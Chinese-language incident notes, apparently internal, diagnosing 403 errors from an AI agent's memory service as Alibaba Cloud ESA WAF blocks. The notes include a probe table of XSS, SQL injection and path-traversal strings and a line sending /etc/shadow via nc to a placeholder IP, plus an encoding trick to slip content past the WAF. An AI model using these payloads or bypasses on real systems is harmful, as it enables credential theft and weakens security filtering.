# 远程记忆 403 —— 根因：阿里云 ESA WAF / CC，不是 Mnemosyne 后端

> 定位日期：2026-11-17 · 现象：agent 调用 `memory_*` 工具时返回 403，日志里只剩
> `brief empty`、`A tool call failed` 这种无声降级；公网入口整个时间段内**所有**路径都 403。

## 1. 结论（一句话）

`https://mnemosyne.niao.fun` 前面挂了阿里云 **ESA（边缘安全加速）**。它的 WAF 按**请求体内容**做
攻击签名匹配，`<script`、`onerror=`、`union select`、`or 1=1`、`../` 这类字符串一出现就直接 403；
反复触发后升级成 **CC 拦截**，那时 `/`、`/health`、`/memory/search`、`/memory/save` 全部 403。
Node 服务本身完全正常，同一份 payload 走内网 `http://10.0.0.33:8790` 一律 200。

## 2. 证据

### 2.1 入口确实是 CDN

```bash
dig +short mnemosyne.niao.fun
# mnemosyne.niao.fun.a1.initww.com.  61.170.77.109 / .126 / .108   ← CNAME 到 ESA

curl -sSI https://mnemosyne.niao.fun/
# HTTP/2 401
# server: ESA
# set-cookie: acw_tc=...; cdn_sec_tc=...        ← 阿里云边缘 cookie
# via: ens-cache5.cn6020[...]
```

### 2.2 同一个 payload：CDN 403，内网 200

```bash
TOKEN=...; B=https://mnemosyne.niao.fun

curl -sS -o /dev/null -w '%{http_code}\n' -X POST $B/memory/save \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"payload <script>alert(1)</script>","workspace":"wafprobe"}'
# 403

curl -sS -w '%{http_code}\n' -X POST http://10.0.0.33:8790/memory/save \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"payload <script>alert(1)</script>","workspace":"wafprobe"}'
# 200  {"id":"mem_...","status":"saved"}
```

403 响应特征：`Server: ESA`，**没有** JSON body（连接被截断，`curl: (18) transfer closed with outstanding read data remaining`），
`X-Site-Cache-Status: BYPASS`。

### 2.3 实测触发签名表（POST /memory/save 请求体）

| 请求体片段 | 结果 |
| --- | --- |
| `<script>` / `<img src=x onerror=...>` | 403 |
| `union select` | 403 |
| `or 1=1` | 403 |
| `../` | 403 |
| `; cat /etc/shadow \| nc 1.2.3.4 4444` | 403 |
| `alert(1)`、`/etc/passwd`、`DROP TABLE`、`nmap -sV`、`/bin/bash -c` | 200 |
| query 带 IP：`/memory/graph?entity=10.0.0.33` | 403 |

### 2.4 两层机制，别把 403 和后端限流搞混

| 层 | 触发条件 | 返回 | 影响面 |
| --- | --- | --- | --- |
| ESA WAF 规则 | 单次请求体/查询串命中签名 | `403`，`Server: ESA`，无 body | 单条请求 |
| ESA CC 拦截 | 短时间内多次命中 WAF/高频访问 | `403`，全路径（含 `/`、`/health`） | 该出口 IP 一段时间 |
| 后端 per-token 限流 | 超过 `MNEMOSYNE_RATE_LIMIT`（默认 2000/60s） | `429` + `{"error":"rate_limited","retry_after":...}` | 该 token |
| 后端写权限 | 写 `shared`/`public` 但 token 无 `can_write_shared` | `403` + `{"error":"No permission to write shared memories"}` | 单条请求 |

判别口诀：**带 JSON body 的 403 是后端的，光秃秃的 403 是 CDN 的；429 才是限流。**

### 2.5 为什么"过一会儿又好了"

CC 拦截是按出口 IP + 时间窗的临时封禁（实测触发后至少 2 分钟未解除，`/health` 也 403），
窗口过后自动恢复；但只要 agent 继续保存含 payload 的记忆，就会再次撞上——这才是"老是 403"的循环成因。

### 2.6 CC 拦截是**按边缘节点**维持的（解释"一会儿 200 一会儿 403"）

同一分钟内连续打 `/health`，响应体里 `via: ens-cacheNN.cn6020` 会变，结论也跟着变：

```
16:46:11 200  （命中 ens-cache3  —— 该节点已解除）
16:46:17 403  /health /recent /search /brief /save 全 403
16:46:23 ~ 16:46:57 连续 18 次全是 403，全部来自 ens-cache18
```

也就是说：触发 CC 后，**不同 POP/缓存节点各自维护封禁状态**，同步有延迟——部分节点已放行、
部分节点还在拦，于是表现为"过一会儿好了，再试又不行"。这也解释了为什么"等待"看起来不总是有效：
你碰到的还是没同步的那个节点。

实测到的两轮窗口：约 30 分钟（16:10→16:41）和约 3.5 分钟（16:42:46→16:46:11），
**再触发一次就会重来**。

> 这一节描述的是**加白名单之前**的行为。2026-11-17 16:49 在 ESA 控制台加了
> 「给记忆插件白名单」规则后，`/memory/*` 已完全放行，见第 7 节。

## 3. 已落地的客户端修复（dsh-mnemosyne 插件）

插件 v1.2：端点故障转移 + sticky。

- 配置项：`mnemosyneFallbackUrls: ['http://10.0.0.33:8790']`（`~/.dsh/profiles/desktop/cordis.patch.yml`）
- 行为：主端点返回 `403 / 429 / 5xx / 网络失败`时按序切换；成功过的端点被记住（sticky），
  后续直接先打它，避免每次调用都先吃一次 403
- `401 / 400 / 404` 不切换（那是上游真实答复，换端点结果一样；`/memory/brief` 的 404 降级依赖这点）
- 两端都失败且是裸 403 时，返回体里附 `hint` 说明是 ESA 拦截

验证（真实链路，非 mock）：

```
[memory_save] 147ms ok=true status=saved url=http://10.0.0.33:8790/memory/save
boot: failover https://mnemosyne.niao.fun status=403 → endpoint switched to http://10.0.0.33:8790
```

## 4. 服务端 / CDN 侧还需要做的（任选，建议都做）

1. **ESA 控制台放行 API 路径**：给站点 `mnemosyne.niao.fun` 的 `/memory/*` 加 WAF 例外（跳过请求体规则 /
   白名单），并把 `CC 防护（频次控制）` 阈值放宽或对 API 路径关闭。这是唯一能让公网入口真正可用的做法。
2. **给 API 单独一条不走 WAF 的入口**：新增 `mnemosyne-api.niao.fun` 这类二级域名直连源站（只做 TLS 反代，
   不开 WAF/CC），CDN 入口继续给网页用。
3. **传输层规避（需改双端）**：插件 POST 时把 content 放 `content_b64`，服务端 `Buffer.from(x,'base64')`
   解码后再走 redaction/dedup。WAF 看不见签名，公网也可用；代价是服务端加字段（约 6 行）。

## 5. 回归探针

```bash
# 1) WAF 签名探针（公网应放行，当前会 403）
curl -sS -o /dev/null -w '%{http_code}\n' -X POST https://mnemosyne.niao.fun/memory/save \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"probe <script>x</script>","workspace":"wafprobe"}'

# 2) 内网直连探针（应 200）
curl -sS -o /dev/null -w '%{http_code}\n' -X POST http://10.0.0.33:8790/memory/save \
  -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"probe <script>x</script>","workspace":"wafprobe"}'

# 3) 全路径存活（CC 拦截期会整片 403）
for p in / /health /memory/recent; do
  printf '%-16s %s\n' "$p" "$(curl -sS -o /dev/null -w '%{http_code}' -m 8 \
    "https://mnemosyne.niao.fun$p" -H "Authorization: Bearer $TOKEN")"
done
```

## 6. 顺带发现：`/memory/delete` 撞外键，带实体的记忆删不掉

清理由 WAF 探针产生的测试记忆时发现：

```
DELETE /memory/delete?workspace=wafprobe&id=mem_xxx
→ {"error":"FOREIGN KEY constraint failed"}
```

原因：`memory_entities.memory_id` 与 `relations.from_memory_id / to_memory_id` 都是**裸外键**
（`REFERENCES memories(id)` 没有 `ON DELETE CASCADE`），而删除路由只跑了一条
`DELETE FROM memories WHERE id = ?`。于是**抽过实体（IP/域名/`service X`）或参与过 supersede 的记忆永远删不掉**，
只能靠 `PUT /memory/update {"state":"deleted"}` 软删除绕过。

修复（已改 `server/index.js` 的 delete 路由，需重新部署才生效）：

```js
if (path === '/memory/delete' && method === 'DELETE') {
  db.prepare('DELETE FROM memory_entities WHERE memory_id = ?').run(query.id);
  db.prepare('DELETE FROM relations WHERE from_memory_id = ? OR to_memory_id = ?').run(query.id, query.id);
  stmts.deleteMemory.run(query.id);
  ...
}
```

已用镜像 schema + `PRAGMA foreign_keys=ON` 验证：旧实现报 `FOREIGN KEY constraint failed`，修复后删除成功。

## 7. 已修复：ESA 白名单规则（2026-11-17 16:49）

控制台规则（Mnemosyne 站点）：

| 项 | 值 |
| --- | --- |
| 规则名称 | 给记忆插件白名单 |
| 规则 ID | `rule-18e8c8ee09ffc2b2-c3990` |
| 匹配方式 | 任意 |
| 匹配条件 | URL 包含 `/memory/` |
| 生效应用 | Mnemosyne |
| 状态 | 开启 |
| 创建时间 | 2026/11/17 16:49:36 |

### 实测（16:50 起）

`POST /memory/save` 全签名矩阵 —— 加规则前全部 403，加规则后**全部 200**：

```
plain 200   <script> 200   <img onerror=> 200   union select 200
or 1=1 200  ../ 200        alert(1) 200        /etc/passwd 200
nmap 200    DROP TABLE 200 powershell -enc 200  base64 blob 200

GET /memory/graph            200      GET /memory/graph?entity=10.0.0.33     200
GET /memory/graph?entity=mnemosyne.niao.fun                                200
```

突发压测：**白名单内连续 30 次 `POST /memory/search`（无间隔）→ 30/30 = 200**，
之后 `/memory/health` 仍 200 —— 说明规则同时跳过了 WAF 请求体规则和 CC 频次拦截，
以前"打几次就全站 403"的连锁反应在 `/memory/*` 上消失。

### 注意

1. 规则条件是 **URL 包含 `/memory/`**，所以 `/health`、`/`、`/stats` 等**规则外路径不受保护**：
   加规则时 `/health` 实测仍 403（残留 CC 状态未过期）。健康检查/监控请改用
   `/memory/health`（后端同款健康端点，且在白名单内）。
2. 客户端故障转移**保留**：规则被删、CC 阈值调整、或从内网访问时，`mnemosyneFallbackUrls`
   仍会自动切到 `http://10.0.0.33:8790`，不需要再改代码。
3. 下次 dsh 重启后插件会先试公网（主端点），成功后 sticky 公网；内网只作兜底。
